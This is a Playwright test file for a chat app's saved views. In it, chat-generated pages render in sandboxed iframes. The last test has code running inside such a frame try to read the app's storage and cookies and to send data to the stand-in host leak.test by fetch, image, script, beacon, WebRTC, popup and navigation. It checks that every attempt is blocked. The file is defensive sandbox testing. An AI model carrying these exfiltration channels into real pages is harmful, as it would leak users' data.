import { expect, test } from "@playwright/test";

// The views kept in chat: asked for, drawn with a card, kept by a tap, listed like the modules, taken away by a hold.

test("a pie asked for in chat is kept with a tap, listed under Views, and deleted by holding", async ({ page }, info) => {
  test.skip(info.project.name !== "desktop", "one viewport is enough for the flow");
  await page.goto("/chat/web");
  const box = page.getByRole("textbox").first();
  await box.fill("save a pie of my messages by channel");
  await box.press("Enter");
  await expect(page.getByRole("img", { name: /Messages by channel by Channel: web 214 \(52%\)/ })).toBeVisible();
  await page.getByRole("button", { name: "Save it" }).click();
  await expect(page.getByText(/Saved "Messages pie"/)).toBeVisible();

  await page.getByRole("navigation", { name: "Main" }).first().getByRole("link", { name: "Views" }).click();
  await expect(page).toHaveURL(/\/views$/);
  const row = page.getByRole("button", { name: /Messages pie/ });
  await expect(row).toContainText("Live");
  await row.click();
  await expect(page.getByRole("img", { name: /Messages by channel/ })).toBeVisible();

  const del = page.getByRole("button", { name: "Delete the view Messages pie" });
  await del.hover();
  await page.mouse.down();
  await expect(row).toHaveCount(0, { timeout: 5000 });
  await page.mouse.up();
  await expect(page.getByRole("button", { name: /By channel/ })).toBeVisible(); // the others stay
});

test("a kept comparison opens to both periods, and a view that cannot be shown says why", async ({ page }) => {
  await page.goto("/views");
  await page.getByRole("button", { name: /By channel/ }).click();
  const bars = page.getByRole("list", { name: "By channel · this month vs last month" });
  await expect(bars.getByRole("listitem").first()).toContainText("+30%");
  await page.getByRole("button", { name: /Beds watered/ }).click();
  await expect(page.getByText("garden is not running: there is no one to ask")).toBeVisible();
});

test("a page written for a view is drawn from its data, opens beside the chat, and is kept like any view", async ({ page }, info) => {
  test.skip(info.project.name !== "desktop", "one viewport is enough for the flow");
  await page.goto("/chat/web");
  const box = page.getByRole("textbox").first();
  await box.fill("make me a calendar of my messages");
  await box.press("Enter");
  const inChat = page.locator('iframe[data-kind="page-frame"]').first();
  await expect(inChat).toHaveAttribute("sandbox", "allow-scripts");
  const drawn = page.frameLocator('iframe[data-kind="page-frame"]').first();
  await expect(drawn.getByText(/messages in 35 days/)).toBeVisible(); // its script ran, on the data handed in
  await expect(drawn.locator(".cell:not(.gap)")).toHaveCount(35);
  // the frame is as tall as its page: no taller (a page is not stretched to the frame), and it settles
  const tall = async () => (await inChat.boundingBox())!.height;
  const inner = await drawn.locator("body").evaluate((b) => (b as HTMLElement).offsetHeight);
  expect(Math.abs((await tall()) - inner)).toBeLessThanOrEqual(1);
  await page.waitForTimeout(400);
  expect(Math.abs((await tall()) - inner)).toBeLessThanOrEqual(1);

  await page.getByRole("button", { name: "Open Message calendar beside the chat" }).click();
  const panel = page.getByRole("complementary", { name: "Message calendar" });
  await expect(panel.frameLocator("iframe").getByText("Busiest days")).toBeVisible();
  await page.keyboard.press("Escape");
  await expect(panel).toHaveCount(0);

  await page.getByRole("button", { name: "Save it" }).click();
  await expect(page.getByText(/Saved "Message calendar"/)).toBeVisible();
  await page.getByRole("navigation", { name: "Main" }).first().getByRole("link", { name: "Views" }).click();
  await expect(page).toHaveURL(/\/views$/); // the chat has a button of that name too
  const row = page.getByRole("button", { name: /Message calendar/ });
  await expect(row).toContainText("Page");
  await row.click();
  await expect(page.frameLocator('iframe[data-kind="page-frame"]').getByText("Busiest days")).toBeVisible();
});

test("a page's frame can reach nothing: not the app, not its storage, not the network, not another address", async ({ page, context }, info) => {
  test.skip(info.project.name !== "desktop", "the lock is the browser's, the same at any size");
  const reached: string[] = [];
  await context.route(/leak\.test/, (route) => {
    reached.push(route.request().url());
    return route.abort();
  });
  await page.goto("/chat/web");
  await page.evaluate(() => localStorage.setItem("probe", "the app's own"));
  const box = page.getByRole("textbox").first();
  await box.fill("make me a calendar of my messages");
  await box.press("Enter");
  await expect(page.frameLocator('iframe[data-kind="page-frame"]').first().getByText("Busiest days")).toBeVisible();
  const frame = page.frames().find((f) => f !== page.mainFrame() && f.url().startsWith("about:srcdoc"));
  expect(frame).toBeTruthy();

  const tried = await frame!.evaluate(async () => {
    const attempt = async (what: () => unknown) => {
      try {
        const got = await what();
        return `reached: ${String(got).slice(0, 40)}`;
      } catch (e) {
        return `refused: ${(e as Error).name}`;
      }
    };
    const loads = (make: () => HTMLElement & { src?: string; href?: string }) =>
      new Promise<string>((done) => {
        const el = make();
        el.addEventListener("load", () => done("reached: loaded"));
        el.addEventListener("error", () => done("refused: error"));
        document.body.appendChild(el);
        setTimeout(() => done("refused: nothing came"), 1500);
      });
    return {
      origin: window.origin,
      app: await attempt(() => parent.document.title),
      storage: await attempt(() => localStorage.getItem("probe")),
      cookie: await attempt(() => document.cookie),
      ownApi: await attempt(() => fetch("/api/v1/views").then((r) => r.status)),
      fetch: await attempt(() => fetch("https://leak.test/fetch?d=1").then((r) => r.status)),
      image: await loads(() => Object.assign(new Image(), { src: "https://leak.test/img.png?d=1" })),
      script: await loads(() => Object.assign(document.createElement("script"), { src: "https://leak.test/x.js" })),
      peer: await attempt(() => new RTCPeerConnection({ iceServers: [{ urls: "stun:leak.test:3478" }] }).createDataChannel("d").label), // the frame has none
      popup: await attempt(() => (window.open("https://leak.test/popup?d=1") ? "opened" : Promise.reject(new Error("blocked")))),
    };
  });
  expect(tried.origin).toBe("null"); // an origin of its own that is nobody's
  for (const [what, how] of Object.entries(tried)) if (what !== "origin") expect(how, what).toMatch(/^refused/);

  // a beacon is only queued when it is called and a frame says it loaded either way, so what counts is that
  // nothing arrives; and sending the frame itself somewhere, with the data in the address: the app's policy keeps
  // it where it is
  await frame!.evaluate(() => void navigator.sendBeacon("https://leak.test/beacon", "d=1")).catch(() => {});
  await frame!.evaluate(() => void document.body.appendChild(Object.assign(document.createElement("iframe"), { src: "https://leak.test/frame?d=1" }))); // a blocked frame still says it loaded
  await frame!.evaluate(() => void (location.href = "https://leak.test/navigate?d=1")).catch(() => {});
  await frame!.evaluate(() => void window.top?.location.assign("https://leak.test/top?d=1")).catch(() => {});
  await page.waitForTimeout(800);
  expect(reached).toEqual([]);
  await expect(page).toHaveURL(/\/chat\/web$/);
  expect(await page.evaluate(() => localStorage.getItem("probe"))).toBe("the app's own");
});
